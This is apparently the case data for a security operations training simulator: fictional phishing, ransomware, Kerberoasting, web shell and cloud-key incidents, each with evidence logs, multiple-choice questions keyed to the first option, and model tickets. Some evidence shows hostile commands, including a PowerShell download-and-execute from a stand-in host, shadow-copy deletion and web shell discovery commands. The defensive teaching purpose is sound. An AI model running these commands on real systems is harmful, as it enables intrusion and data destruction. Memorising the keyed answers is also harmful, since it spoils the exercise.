/* SOC Shift simulator. Every case is fictional: addresses come from documentation ranges, domains end in .example.
   ev: evidence the analyst can open [title, html]
   steps: decisions; first option is correct (shuffled by the app)
   ticket: a model ticket to compare with
   In evidence: <mark> highlights are added only in the debrief, via key: */
(function () {
  var R = String.raw;
  function S(q, o, x) { return { q: q, o: o, a: 0, x: x }; }
  window.CASES = [
    {
      id: "c1", lvl: 1, sev: "Medium", src: "Email gateway", title: "User reported a suspicious email",
      alert: "User <b>mlopez</b> (HR) clicked \"Report phishing\" on a message titled <b>\"Your mailbox is full - verify now\"</b>.",
      ev: [
        ["Email headers", "<pre>From: \"IT Support\" &lt;support@contoso-helpdesk.example&gt;\nReply-To: admin@mail-verify.example\nSPF: pass (contoso-helpdesk.example)\nDKIM: none\nDMARC: none\nOur real domain: contoso.example</pre>"],
        ["Link check (sandbox)", "<pre>hxxps://contoso-login.example/verify\nDomain age: 2 days\nPage: copy of the Microsoft sign-in page\nForm sends the password to 203.0.113.90</pre>"],
        ["Who received it", "<pre>Delivered to: 14 mailboxes\nReported by:  1 (mlopez)</pre>"],
        ["Web proxy log", "<pre>10:12  jchen   contoso-login.example  ALLOWED  GET\n10:13  jchen   contoso-login.example  ALLOWED  POST 211 bytes\n10:20  mlopez  (no visits)</pre>"]
      ],
      steps: [
        S("What is your verdict?", ["True positive: credential phishing", "False positive: SPF passed, so it's real", "Benign: it's an IT awareness message", "True positive: ransomware infection"], "SPF passed only for the attacker's OWN look-alike domain. The 2-day-old domain with a fake sign-in page settles it."),
        S("Which user is in the most danger?", ["jchen, who sent data to the fake page", "mlopez, who reported the message", "All 14 recipients equally", "Nobody, since no file was opened"], "The POST of 211 bytes means a form was submitted. jchen probably typed a password."),
        S("What do you do first?", ["Reset jchen's password and revoke sessions", "Email all the staff a reminder about phishing", "Reinstall Windows on the laptop of mlopez", "Wait for jchen to call the help desk"], "Cut off the stolen password first. Then remove the 14 emails and block both domains."),
        S("Which ATT&CK technique is it?", ["T1566.002 Spearphishing Link", "T1566.001 Spearphishing Attachment", "T1486 Data Encrypted for Impact", "T1110.003 Password Spraying"], "It was delivered by a link.")
      ],
      ticket: "Summary: Credential phishing sent to 14 mailboxes; user jchen submitted credentials at 10:13.\nEvidence: Sender used look-alike domain contoso-helpdesk[.]example. Link hxxps://contoso-login[.]example is 2 days old and copies the Microsoft sign-in page. Proxy shows a POST from jchen. mlopez did not visit.\nVerdict: True positive (T1566.002).\nActions: Reset jchen's password, revoked sessions, removed 14 emails, blocked both domains.\nNext: Review jchen's sign-ins, MFA devices and inbox rules since 10:13. Thank mlopez for reporting.",
      lesson: "SPF pass only means the sender may send for THAT domain. Always compare it with your real domain."
    },
    {
      id: "c2", lvl: 1, sev: "High", src: "SIEM", title: "Port scan from an internal host",
      alert: "Host <b>10.0.8.20</b> connected to <b>1,024 ports</b> on 40 servers in 6 minutes.",
      ev: [
        ["Asset lookup", "<pre>10.0.8.20 = VULNSCAN-01\nOwner: Security team\nRole:  Vulnerability scanner</pre>"],
        ["Change calendar", "<pre>CHG-2291  Monthly vulnerability scan\nWindow: today 01:00-05:00\nSource: VULNSCAN-01   Status: Approved</pre>"],
        ["Alert time", "<pre>First seen: 01:14\nLast seen:  01:20</pre>"],
        ["Host health (EDR)", "<pre>VULNSCAN-01: no detections\nProcess: nessusd (signed)\nLogged-on user: svc_scan</pre>"]
      ],
      steps: [
        S("What is your verdict?", ["Benign true positive", "True positive: an attacker is scanning", "False negative", "False positive: no scan took place"], "A scan really happened, so the rule was right. It was approved, so it's benign."),
        S("Which evidence matters most?", ["The approved change matches host and time", "The scan was finished in only six minutes", "The address starts with 10, so it's internal", "The alert severity was set to High"], "Attackers also use internal hosts. The matching host, time window and approval are what clear it."),
        S("What do you do?", ["Close it with the change number, and suggest a narrow exclusion", "Isolate the scanner from the network straight away", "Close it without notes, because it's obviously fine", "Exclude all 10.x addresses from the port scan rule"], "Exclude only this host and this rule. Excluding all of 10.x would blind you to real internal scanning.")
      ],
      ticket: "Summary: Port scan alert from 10.0.8.20 was the approved monthly vulnerability scan.\nEvidence: Asset is VULNSCAN-01 (Security team). CHG-2291 approved, window 01:00-05:00; activity 01:14-01:20. EDR clean; process nessusd is signed.\nVerdict: Benign true positive.\nActions: Closed.\nNext: Ask detection team to exclude VULNSCAN-01 from this rule during approved windows.",
      lesson: "Check the asset and the change calendar early. They solve many alerts in one minute."
    },
    {
      id: "c3", lvl: 1, sev: "High", src: "SIEM", title: "Many failed logons, then a success",
      alert: "<b>38 accounts</b> had failed VPN logons from <b>198.51.100.23</b> within 9 minutes. One logon succeeded.",
      ev: [
        ["VPN log", "<pre>03:02:11 FAIL    aadams\n03:02:24 FAIL    bkim\n03:02:39 FAIL    cbrown\n... 35 more users, 1 try each ...\n03:11:02 SUCCESS rpatel</pre>"],
        ["IP reputation", "<pre>198.51.100.23\nType: hosting provider\nAbuse reports: 212 (SSH and VPN attacks)</pre>"],
        ["User: rpatel", "<pre>Role: Accountant\nNormal logon: 08:00-17:00, Iowa\nMFA on VPN: NOT enrolled</pre>"],
        ["After the logon", "<pre>03:13 rpatel  opened \\\\FILES01\\Finance\n03:15 rpatel  copied 340 files</pre>"]
      ],
      steps: [
        S("Which attack is this?", ["Password spraying that succeeded", "Brute force against one account", "A user who forgot the password", "Denial of service on the VPN"], "One try each across many accounts. It avoids lockout."),
        S("How severe is it now?", ["High or critical: active access and data copied", "Low: just one account out of 38 was affected", "Medium: wait to see if it happens again", "Informational: the VPN did what it should"], "The attacker is inside and is already copying finance files."),
        S("What do you do first?", ["Disable rpatel, end the VPN session, then escalate", "Block the IP address only, then close the ticket", "Email rpatel to ask if it was really them", "Reset the passwords of the 37 other users first"], "Cut off the live session. Blocking one IP isn't enough, as they can come back from another."),
        S("What is the best long-term fix?", ["Require MFA for every VPN account", "Make the passwords expire every week", "Close the VPN on nights and weekends", "Lock accounts after one failed logon"], "With MFA, the guessed password alone would not have worked.")
      ],
      ticket: "Summary: Password spray from 198.51.100.23 succeeded on rpatel at 03:11; 340 finance files copied.\nEvidence: 38 accounts, 1 attempt each, 03:02-03:11. IP is a hosting provider with 212 abuse reports. rpatel normally works 08:00-17:00 and has no MFA on VPN. 03:15 copied 340 files from FILES01\\Finance.\nVerdict: True positive, critical (T1110.003, T1078).\nActions: Account disabled, VPN session ended, IP blocked, escalated to Tier 2 by phone.\nNext: Identify the 340 files, check other logons from this IP, enforce MFA on VPN.",
      lesson: "Always look for the ONE success hidden after the failures."
    },
    {
      id: "c4", lvl: 2, sev: "High", src: "EDR", title: "Word started PowerShell",
      alert: "On <b>FIN-LT-22</b> (user <b>dwest</b>), <b>winword.exe</b> started <b>powershell.exe</b> with an encoded command.",
      ev: [
        ["Process tree", "<pre>outlook.exe\n └ winword.exe  Invoice_8841.docm\n    └ powershell.exe -nop -w hidden -enc SQBF...\n       └ rundll32.exe C:\\Users\\dwest\\AppData\\Local\\Temp\\k.dll,Start</pre>"],
        ["Decoded command", "<pre>IEX (New-Object Net.WebClient)\n .DownloadString('hxxp://cdn-docs.example/a')</pre>"],
        ["Network", "<pre>14:03 -> 203.0.113.7:80    (download)\n14:05 -> 203.0.113.61:443  every 60 sec</pre>"],
        ["Changes on the host", "<pre>14:05 Scheduled task created: \"OfficeSync\"\n      runs rundll32 ...\\Temp\\k.dll every 15 min</pre>"],
        ["Same hash elsewhere", "<pre>Invoice_8841.docm delivered to 6 users\nOpened by: dwest only</pre>"]
      ],
      steps: [
        S("What is your verdict?", ["True positive: the malware is running", "False positive: Word updates use PowerShell", "Benign: an approved finance macro", "Not enough evidence for any decision"], "A macro document, a hidden download, a DLL in Temp, and a beacon. The chain is complete."),
        S("What do the 60-second connections mean?", ["Beaconing to a command and control server", "A finance report that uploads in small parts", "Windows checking the time with a server", "The browser refreshing an open web page"], "The DLL is phoning home to 203.0.113.61."),
        S("What do you do first?", ["Isolate FIN-LT-22 through EDR", "Shut the laptop down by holding power", "Delete only the Word document", "Run Windows Update on the laptop"], "Isolation stops the beacon and keeps the memory evidence."),
        S("What must be removed besides the DLL?", ["The scheduled task \"OfficeSync\"", "The Outlook program on this laptop", "The user's home printer connection", "The company's Word license key"], "That's the persistence (T1053.005). Leave it and the malware returns."),
        S("What about the other five recipients?", ["Remove the email and confirm nobody opened it", "Nothing, because only dwest opened the file", "Isolate all five of their laptops right now", "Reply to the sender and ask them to stop"], "Scope, then clean up. Isolation isn't needed without signs of execution.")
      ],
      ticket: "Summary: FIN-LT-22 (dwest): malicious Word macro ran hidden PowerShell at 14:03 and began C2 beaconing; host isolated.\nEvidence: outlook > winword (Invoice_8841.docm) > powershell -enc > rundll32 k.dll. Download from hxxp://cdn-docs[.]example. Beacon to 203.0.113.61:443 every 60 s. Task \"OfficeSync\" runs the DLL every 15 min.\nVerdict: True positive, high (T1566.001, T1204.002, T1059.001, T1218.011, T1053.005).\nActions: Host isolated, domain and both IPs blocked, email removed from 6 mailboxes, escalated to Tier 2.\nNext: Capture memory, reset dwest's credentials, search all hosts for k.dll's hash and both IPs.",
      lesson: "Follow the tree: parent, child, command, network, persistence. Then ask who else."
    },
    {
      id: "c5", lvl: 2, sev: "Medium", src: "Entra ID", title: "Impossible travel",
      alert: "<b>tnguyen</b> signed in from <b>Chicago</b> at 09:02 and from <b>Amsterdam</b> at 09:31.",
      ev: [
        ["Sign-in details", "<pre>09:02 Chicago    LAPTOP-TN (managed)  Outlook\n09:31 Amsterdam  LAPTOP-TN (managed)  Teams\nMFA: satisfied by existing token (both)</pre>"],
        ["IP lookup: Amsterdam", "<pre>192.0.2.77\nOwner: company VPN provider\nListed as: corporate VPN exit, EU-West</pre>"],
        ["VPN log", "<pre>09:29 tnguyen connected  gateway: EU-West\nDevice: LAPTOP-TN</pre>"],
        ["Account activity", "<pre>Inbox rules: none new\nMFA devices: no change\nFiles: normal volume</pre>"]
      ],
      steps: [
        S("What is your verdict?", ["False positive: the user joined the company VPN", "True positive: the account was taken over", "True positive: the laptop was stolen", "Benign: the user flew to Amsterdam"], "Same managed laptop, and the VPN log shows it joining the EU gateway at 09:29."),
        S("Which detail is the strongest proof?", ["The VPN log matches the device, time and IP", "Teams is an application that people trust", "Only 29 minutes passed between the sign-ins", "Amsterdam is a city that is usually safe"], "Three things match across two independent logs."),
        S("How do you close it?", ["Close with evidence; suggest labeling VPN exits as known", "Disable the account for now, just to be completely safe", "Close it with the note \"user is traveling this week\"", "Turn off the impossible travel rule for all of the staff"], "Adding the VPN exit addresses as trusted or named locations stops repeats without killing the rule.")
      ],
      ticket: "Summary: Impossible travel for tnguyen (Chicago to Amsterdam, 29 min) caused by the company VPN.\nEvidence: Both sign-ins from managed device LAPTOP-TN. 192.0.2.77 is our VPN exit EU-West. VPN log shows tnguyen connected at 09:29. No new inbox rules, MFA changes or unusual file access.\nVerdict: False positive.\nActions: Closed, no user impact.\nNext: Ask detection team to add VPN exit IPs to named locations.",
      lesson: "Same alert, two stories. The device and VPN log tell you which one is true."
    },
    {
      id: "c6", lvl: 2, sev: "High", src: "Microsoft 365", title: "New inbox rule hides mail",
      alert: "<b>pgrant</b> (Accounts Payable) created an inbox rule: move mail containing <b>\"invoice\"</b> or <b>\"payment\"</b> to <b>RSS Feeds</b>.",
      ev: [
        ["Sign-ins today", "<pre>08:05 Iowa   DESK-PG (managed)      MFA: approved\n11:47 Lagos  unknown device, Chrome  MFA: satisfied by token</pre>"],
        ["Rule created", "<pre>11:52  from the Lagos session</pre>"],
        ["Sent mail", "<pre>12:06 To: supplier-billing@northwind.example\n\"Please use our NEW bank details for the\n attached invoice, $48,200\"</pre>"],
        ["Yesterday's clicks", "<pre>16:40 pgrant visited hxxps://docs-share.example\nCategory: new domain, sign-in page</pre>"]
      ],
      steps: [
        S("What is your verdict?", ["True positive: business email compromise", "False positive: the user is sorting mail", "Benign: the user is working from Lagos", "True positive: ransomware on DESK-PG"], "Unknown device, hiding rule, then a bank detail change."),
        S("How did the attacker get past MFA?", ["They stole a session token through a fake sign-in page", "They guessed the six-digit code on the first attempt", "They called Microsoft to have MFA switched off", "MFA works only inside the company's own offices"], "\"Satisfied by token\" plus yesterday's visit to a fake sign-in page points to AiTM phishing."),
        S("What contains the account?", ["Revoke sessions, reset password, remove the rule", "Reset the password only, then watch for a week", "Delete the inbox rule only, then close the ticket", "Ask pgrant to log out and then log back in"], "A stolen token can survive until sessions are revoked."),
        S("What is the most urgent call outside IT?", ["Finance and the supplier, to stop the payment", "The press, to warn the public of the fraud", "The internet provider, to block all of Lagos", "Everyone in the company, by group message"], "Money moves fast. Call using a known phone number, not one from the email.")
      ],
      ticket: "Summary: Mailbox of pgrant (Accounts Payable) compromised; attacker requested a $48,200 payment to new bank details at 12:06.\nEvidence: 11:47 sign-in from Lagos on an unknown device, MFA satisfied by token. 11:52 inbox rule hiding \"invoice\" and \"payment\". 12:06 fraudulent email to Northwind. 16:40 yesterday user visited hxxps://docs-share[.]example (likely AiTM phishing).\nVerdict: True positive, critical (T1557, T1564.008, T1534).\nActions: Sessions revoked, password reset, rule removed, MFA devices reviewed. Finance and supplier called to stop payment. Escalated.\nNext: Review all mail sent since 11:47, find others who visited docs-share[.]example, block it.",
      lesson: "Inbox rule + money talk = BEC. Protect the payment as well as the account."
    },
    {
      id: "c7", lvl: 2, sev: "Medium", src: "DNS monitoring", title: "Strange DNS queries",
      alert: "<b>MKT-PC-07</b> made <b>11,400 DNS queries</b> to one domain in an hour.",
      ev: [
        ["Sample queries", "<pre>4d5a90000300.x.sync-stat.example  TXT\n04000000ffff.x.sync-stat.example  TXT\nb80000000000.x.sync-stat.example  TXT</pre>"],
        ["Domain info", "<pre>sync-stat.example\nRegistered: 5 days ago\nSeen on other hosts here: no</pre>"],
        ["Process (EDR)", "<pre>C:\\ProgramData\\svcsync.exe\nSigned: no\nFirst seen: 4 days ago, only on MKT-PC-07</pre>"],
        ["Normal baseline", "<pre>Typical PC here: 300-900 queries per hour,\nover 100+ domains, mostly A and AAAA</pre>"]
      ],
      steps: [
        S("What is most likely happening?", ["DNS tunneling, probably sending data out", "A DGA that is looking for its C2 server", "A normal antivirus cloud reputation lookup", "A web browser loading a page with many ads"], "One domain, unique encoded names, TXT records, huge volume. A DGA would try many domains."),
        S("What makes the process suspicious?", ["Unsigned, rare, and in an unusual folder", "It's using the internet during work hours", "Its name is written in lowercase letters", "It was installed on a marketing computer"], "One host only, four days old, and unsigned in ProgramData."),
        S("Best next action?", ["Isolate the host, block the domain, and escalate", "Block all DNS traffic for the entire company", "Restart the computer and see if it continues", "Raise the DNS alert threshold to 20,000"], "Stop the leak and keep the evidence."),
        S("Which question must the report answer?", ["What data left, and for how long?", "Which brand is the computer?", "Who bought the domain for them?", "How fast is the DNS server?"], "Impact decides whether legal and customers must be told.")
      ],
      ticket: "Summary: MKT-PC-07 is likely sending data out through DNS tunneling to sync-stat[.]example; host isolated.\nEvidence: 11,400 TXT queries in 1 hour (baseline 300-900) with unique hex-like names. Domain registered 5 days ago. Process C:\\ProgramData\\svcsync.exe is unsigned and seen only on this host for 4 days.\nVerdict: True positive, high (T1071.004, T1048).\nActions: Host isolated, domain blocked, file hash collected, escalated.\nNext: Determine what data left and since when; find how svcsync.exe arrived; search all hosts for hash and domain.",
      lesson: "Tunneling: many names, ONE domain. DGA: many domains that don't exist."
    },
    {
      id: "c8", lvl: 2, sev: "Low", src: "EDR", title: "Encoded PowerShell on a server",
      alert: "<b>powershell.exe -EncodedCommand</b> ran on <b>APP-SRV-03</b> as <b>svc_deploy</b>.",
      ev: [
        ["Process tree", "<pre>ccmexec.exe  (software management agent)\n └ powershell.exe -EncodedCommand RwBl...</pre>"],
        ["Decoded command", "<pre>Get-HotFix | Export-Csv \\\\MGMT01\\reports\\patch.csv</pre>"],
        ["How common is it?", "<pre>Same command: 212 servers\nEvery Tuesday 02:00 for 7 months</pre>"],
        ["Network", "<pre>APP-SRV-03 -> MGMT01:445 (internal)\nNo internet connections</pre>"]
      ],
      steps: [
        S("What is your verdict?", ["Benign true positive: a routine patch report", "True positive: malware that hides its commands", "True positive: credentials are being stolen", "False negative: the alert should not be here"], "It really is encoded PowerShell, run by a management tool to list installed patches."),
        S("Which clue is the strongest?", ["Decoded content, parent and 7-month pattern all agree", "The alert severity is Low, so it can't be important", "The account name has the word deploy in it somewhere", "Servers are protected better than user laptops are"], "Never clear it on severity or a friendly name. Attackers choose friendly names."),
        S("How do you tune it?", ["Exclude this exact command from this parent and account", "Exclude all PowerShell that runs on any of the servers", "Exclude everything that the svc_deploy account does", "Remove the encoded PowerShell rule from the SIEM"], "If svc_deploy is stolen later, you still want an alert on anything different.")
      ],
      ticket: "Summary: Encoded PowerShell on APP-SRV-03 is the weekly patch report from the management agent.\nEvidence: Parent ccmexec.exe. Decoded: Get-HotFix exported to \\\\MGMT01\\reports. Same command on 212 servers every Tuesday 02:00 for 7 months. Internal traffic only.\nVerdict: Benign true positive.\nActions: Closed.\nNext: Suggest an exclusion limited to this command, parent and account.",
      lesson: "Encoded isn't evil. Decode it, check the parent, check how common it is."
    },
    {
      id: "c9", lvl: 3, sev: "Critical", src: "EDR", title: "Shadow copies deleted",
      alert: "<b>vssadmin delete shadows /all /quiet</b> ran on <b>FILES01</b> as <b>adm_kross</b>.",
      ev: [
        ["FILES01 timeline", "<pre>02:41 4624 type 10 adm_kross from 10.0.3.55\n02:44 antivirus service stopped\n02:47 vssadmin delete shadows /all /quiet\n02:48 locker.exe started from C:\\PerfLogs</pre>"],
        ["File activity", "<pre>02:48-02:50  6,200 files renamed to *.lck9\nNew file in each folder: HOW_TO_RESTORE.txt</pre>"],
        ["Who is 10.0.3.55?", "<pre>HR-PC-11 (user: lfox)\nEDR alert 3 days ago: infostealer, marked \"cleaned\"</pre>"],
        ["Other logons: adm_kross", "<pre>02:43 SQL02   type 10 from 10.0.3.55\n02:46 BACKUP1 type 10 from 10.0.3.55</pre>"],
        ["Firewall, last 24 h", "<pre>FILES01 -> 198.51.100.200:443   212 GB out\n(22:10-01:55)</pre>"]
      ],
      steps: [
        S("What is happening?", ["Ransomware is encrypting FILES01 right now", "An admin is cleaning up some old files", "A backup job is compressing the files", "A disk on the file server is failing"], "Shadow copies deleted, antivirus stopped, mass renames, and a ransom note."),
        S("Which machines do you isolate right now?", ["FILES01, SQL02, BACKUP1 and HR-PC-11", "FILES01 only, as the others look normal", "HR-PC-11 only, because it started there", "None, until the manager wakes at 8 a.m."], "adm_kross reached all of them from HR-PC-11. The backup server matters most for recovery."),
        S("What else must happen in the first minutes?", ["Disable adm_kross and phone the incident lead", "Email a report and wait for a manager's reply", "Pay the ransom quickly, before the price rises", "Restore the files from BACKUP1 straight away"], "Cut access and call. Restoring while the attacker is inside risks losing the backups too."),
        S("What does the 212 GB upload tell you?", ["Data was likely stolen first: double extortion", "The backup was safely copied into the cloud", "The server was downloading its Windows updates", "The users had been watching videos overnight"], "Legal and leadership need to know, since this may be a reportable breach."),
        S("What was the missed chance three days ago?", ["The infostealer was cleaned, but credentials weren't reset", "The HR computer was too old to run the latest antivirus", "The firewall should block all traffic after 10 p.m. daily", "The user lfox should never have had a computer at all"], "Infostealers take passwords. Cleaning the PC doesn't un-steal them.")
      ],
      ticket: "Summary: Active ransomware on FILES01 since 02:48 using adm_kross; 212 GB likely exfiltrated beforehand.\nEvidence: 02:41 RDP from HR-PC-11 (10.0.3.55). AV stopped, shadow copies deleted, locker.exe renamed 6,200 files to .lck9. adm_kross also reached SQL02 and BACKUP1. 212 GB sent to 198.51.100.200 from 22:10 to 01:55. HR-PC-11 had an infostealer 3 days ago.\nVerdict: True positive, critical (T1490, T1486, T1021.001, T1041, T1685).\nActions: Isolated FILES01, SQL02, BACKUP1, HR-PC-11. Disabled adm_kross. Blocked 198.51.100.200. Phoned incident lead at [time].\nNext: Scope all adm_kross logons, protect offline backups, identify the stolen data, involve legal and leadership.",
      lesson: "After an infostealer, always reset the passwords. \"Cleaned\" isn't \"closed\"."
    },
    {
      id: "c10", lvl: 3, sev: "High", src: "SIEM", title: "Unusual Kerberos tickets",
      alert: "User <b>intern04</b> requested <b>73 service tickets</b> (event 4769) in 40 seconds.",
      ev: [
        ["Event 4769 sample", "<pre>Account: intern04\nService: svc_sql, svc_backup, svc_web, ...\nTicket encryption type: 0x17 (RC4)\nClient: 10.0.5.91</pre>"],
        ["Normal here", "<pre>Typical user: 5-15 tickets per hour\nEncryption: 0x12 (AES256)</pre>"],
        ["Host 10.0.5.91", "<pre>INTERN-LT-04\nProcess: powershell.exe\nScript block (4104): Invoke-Kerberoast</pre>"],
        ["svc_backup account", "<pre>Member of: Domain Admins\nPassword last set: 6 years ago</pre>"]
      ],
      steps: [
        S("Which attack is this?", ["Kerberoasting", "Pass the hash", "Password spraying", "Golden ticket"], "Many service tickets, forced to weak RC4, and the script names itself. T1558.003."),
        S("What does the attacker do next?", ["Crack the service passwords offline", "Restart the domain controller remotely", "Send phishing email to the interns", "Encrypt the intern's laptop drive"], "No more failed logons will appear. The guessing happens on their own computer."),
        S("Which account worries you the most?", ["svc_backup: admin rights, old password", "intern04: the one who sent the requests", "svc_web: it's facing the internet", "The local Guest account on the laptop"], "If cracked, svc_backup gives the whole domain."),
        S("What is the best response?", ["Isolate the laptop, disable intern04, reset the service passwords", "Reset intern04's password only and then continue to monitor", "Give every one of the interns a security awareness course", "Turn off Kerberos for the domain until the weekend"], "Long random passwords (or managed service accounts) and removing svc_backup from Domain Admins fix the root issue."),
        S("Should you assume the intern did it?", ["No, the account may be stolen; check the evidence", "Yes, since the events contain the intern's name", "Yes, because interns usually try hacking tools", "No, because interns don't have the skill for it"], "An account isn't a person. Stay neutral in your notes.")
      ],
      ticket: "Summary: Kerberoasting from INTERN-LT-04 using account intern04; 73 service tickets requested in 40 s.\nEvidence: 4769 events with RC4 (0x17); baseline is AES (0x12), 5-15 per hour. 4104 shows Invoke-Kerberoast. svc_backup is a Domain Admin with a 6-year-old password.\nVerdict: True positive, high (T1558.003).\nActions: Laptop isolated, intern04 disabled, escalated to Tier 2 and the AD team.\nNext: Reset all 73 service passwords, svc_backup first. Watch for logons by those accounts. Find how the laptop or account was compromised. Person's involvement NOT confirmed.",
      lesson: "Kerberoasting goes quiet after the ticket request. Act before the cracking finishes."
    },
    {
      id: "c11", lvl: 3, sev: "Critical", src: "Web server", title: "Web server ran whoami",
      alert: "On <b>WEB01</b>, the IIS process <b>w3wp.exe</b> started <b>cmd.exe /c whoami</b>.",
      ev: [
        ["Web access log", "<pre>04:10 198.51.100.9 POST /upload.aspx        200\n04:11 198.51.100.9 GET  /files/img01.aspx   200\n04:12 198.51.100.9 POST /files/img01.aspx   200\n04:13 198.51.100.9 POST /files/img01.aspx   200</pre>"],
        ["New file", "<pre>C:\\inetpub\\wwwroot\\files\\img01.aspx\nCreated: 04:10   Size: 1.4 KB\nContains: Request[\"c\"] ... Process.Start</pre>"],
        ["Commands run", "<pre>whoami\nipconfig /all\nnet group \"Domain Admins\" /domain</pre>"],
        ["Outbound from WEB01", "<pre>No unusual connections yet</pre>"]
      ],
      steps: [
        S("What is img01.aspx?", ["A web shell", "A product photo", "A web server log", "A security patch"], "A tiny script in the upload folder that runs any command sent to it. T1505.003."),
        S("How did it get there?", ["Through the site's upload page, which accepts scripts", "Through a phishing email that an administrator opened", "Through a USB drive plugged into the web server", "Through a Windows update that went wrong at night"], "04:10: POST to upload.aspx, and the file appears the same minute."),
        S("What stage is the attacker in?", ["Discovery: learning about the system and domain", "Impact: destroying the website and its database", "Exfiltration: sending out the customer database", "Reconnaissance: only looking from the outside"], "whoami, ipconfig and net group are \"where am I?\" commands. You caught it early."),
        S("WEB01 takes customer orders. What do you do?", ["Escalate now, and recommend isolation to the incident lead", "Isolate it silently, then mention it in your shift notes", "Delete the file yourself, and close the alert as resolved", "Wait for outbound traffic, so that you have more proof"], "Business-critical, so get a quick decision from someone with authority. Deleting the file destroys evidence and leaves the hole open.")
      ],
      ticket: "Summary: Web shell on WEB01 (/files/img01.aspx) uploaded at 04:10 from 198.51.100.9; attacker running discovery commands.\nEvidence: POST to /upload.aspx at 04:10, file created the same minute, w3wp.exe > cmd.exe whoami, ipconfig, net group \"Domain Admins\". No unusual outbound traffic yet.\nVerdict: True positive, critical (T1190, T1505.003, T1033, T1069.002).\nActions: Phoned incident lead, recommended isolation, blocked 198.51.100.9, preserved the file and logs.\nNext: Search other web servers for new .aspx files, fix the upload page, check for logons from WEB01 to other hosts.",
      lesson: "A web server process starting a command shell is nearly always bad."
    },
    {
      id: "c12", lvl: 3, sev: "High", src: "AWS GuardDuty", title: "Cloud key used from a new country",
      alert: "Access key of <b>ci-build-user</b> was used from <b>203.0.113.150</b>, never seen before.",
      ev: [
        ["CloudTrail", "<pre>06:01 GetCallerIdentity\n06:02 ListBuckets\n06:04 CreateUser       name=support-svc\n06:05 AttachUserPolicy AdministratorAccess\n06:06 CreateAccessKey  user=support-svc\n06:09 RunInstances     20 x GPU, ap-southeast-1</pre>"],
        ["Normal use of this key", "<pre>Only from the build server 192.0.2.10\nOnly S3 uploads</pre>"],
        ["GitHub search", "<pre>Key committed to a public repository\nyesterday at 17:45</pre>"],
        ["Billing", "<pre>Region ap-southeast-1: never used before</pre>"]
      ],
      steps: [
        S("What happened?", ["A leaked key was found and abused", "The build server changed its address", "AWS was testing the account security", "A developer was working from home"], "The key went public at 17:45. Bots search for exactly this."),
        S("What are the 20 GPU servers for?", ["Cryptomining, paid for by the company", "Building the company's software faster", "A backup of the company's S3 buckets", "Testing the website before its release"], "GPUs in a region you never use. The bill grows every hour."),
        S("You disable the leaked key. Why isn't that enough?", ["The attacker made another admin user, support-svc", "AWS keys start working again after 24 hours", "The key must also be deleted from the laptop", "The build server will create it again at night"], "That's their persistence. Remove support-svc and its key too."),
        S("Best order of actions?", ["Disable both keys, stop the servers, review CloudTrail", "Make the repository private, then wait for the next alert", "Stop the servers, then close the case as a billing error", "Delete the entire AWS account and then start a new one"], "Access first, then the damage, then the scope: were the buckets read?")
      ],
      ticket: "Summary: ci-build-user's AWS key leaked on GitHub (17:45 yesterday) and was abused from 203.0.113.150 at 06:01.\nEvidence: CloudTrail shows GetCallerIdentity, ListBuckets, CreateUser support-svc with AdministratorAccess, CreateAccessKey, and 20 GPU instances in ap-southeast-1. Normal use is S3 uploads from 192.0.2.10 only.\nVerdict: True positive, high (T1078.004, T1136.003, T1496).\nActions: Both access keys disabled, support-svc locked, GPU instances stopped, escalated to cloud team.\nNext: Check whether any bucket data was read, rotate other secrets in the repository, add secret scanning, limit the build user to S3.",
      lesson: "After a stolen key, look for what it CREATED: users, keys, roles, servers."
    }
  ];

  /* Rapid triage: e = 1 escalate, e = 0 close with a note */
  window.TRIAGE = [
    ["One failed logon for a sales rep at 08:01, then a success from the same office PC.", 0, "A typo on a Monday morning. Same device, same place."],
    ["Event 1102 (Security log cleared) on a domain controller at 03:20. No change ticket.", 1, "Clearing logs on a domain controller without approval is a serious sign."],
    ["Antivirus blocked and quarantined a known adware installer on a laptop. No other activity.", 0, "Blocked, low risk, no follow-up behavior. Note it and close."],
    ["excel.exe started cmd.exe, which started certutil.exe with a web address.", 1, "Office launching a downloader is a malicious document pattern."],
    ["An internal vulnerability scanner touched 2,000 ports during its approved window.", 0, "Benign true positive. Record the change number."],
    ["A user approved an MFA prompt at 02:10 after denying 14 others.", 1, "MFA fatigue. Treat the account as taken over."],
    ["Firewall blocked one inbound connection to port 23 from the internet.", 0, "Background internet noise. It was blocked."],
    ["A service account logged on by remote desktop to a finance server.", 1, "Service accounts shouldn't use interactive RDP."],
    ["A workstation uploaded 60 GB to an unknown host overnight.", 1, "Possible exfiltration. Wrong direction, size and time."],
    ["Chrome contacted an ad network that is on a low-confidence blocklist.", 0, "Common browsing noise. A weak source with no other signs."],
    ["A new Domain Admin was added by a help desk account. Nobody in IT knows why.", 1, "Unapproved top-level privileges. Escalate immediately."],
    ["A laptop missed its antivirus update by one day. It was switched off yesterday.", 0, "Explained. It will update when it's back on."],
    ["lsass.exe was opened by procdump.exe on an HR laptop.", 1, "Dumping LSASS steals credentials. HR has no reason to do it."],
    ["A user locked their account right after changing the password. Their phone still has the old one.", 0, "The phone keeps trying the old password. Very common."],
    ["DNS shows 600 NXDOMAIN answers for random names from one PC in 10 minutes.", 1, "Looks like a DGA: malware searching for its controller."],
    ["IT remote support software was used by IT on a laptop, with an open help desk ticket.", 0, "Authorized and documented. Add the ticket number."],
    ["The same remote support software appears on a PC. No ticket, and the user got a call from \"Microsoft\".", 1, "A tech support scam. Same tool, different story."],
    ["A web scan against the public site returned only 404 and 403 codes.", 0, "Attempts that failed. Happens every day. Note the IP."],
    ["SQL injection attempts on the public site. One returned 200 with 18 MB.", 1, "A large successful response may be stolen data."],
    ["A server in the EDR console has been offline for 6 days, but it answers on the network.", 1, "The sensor may have been turned off. Investigate the blind spot."],
    ["Windows Defender updated its definitions on 400 PCs at noon.", 0, "Routine."],
    ["A contractor's account, whose contract ended last month, logged in by VPN.", 1, "Nobody should be using it. Disable and investigate."],
    ["A backup account read 90,000 files on the file server at its usual nightly time.", 0, "Normal backup behavior. Confirm that source, time and volume match the baseline."],
    ["The backup account read 90,000 files at 2 p.m. from a marketing laptop.", 1, "Right account, wrong place, wrong time. Likely stolen credentials."]
  ];
})();
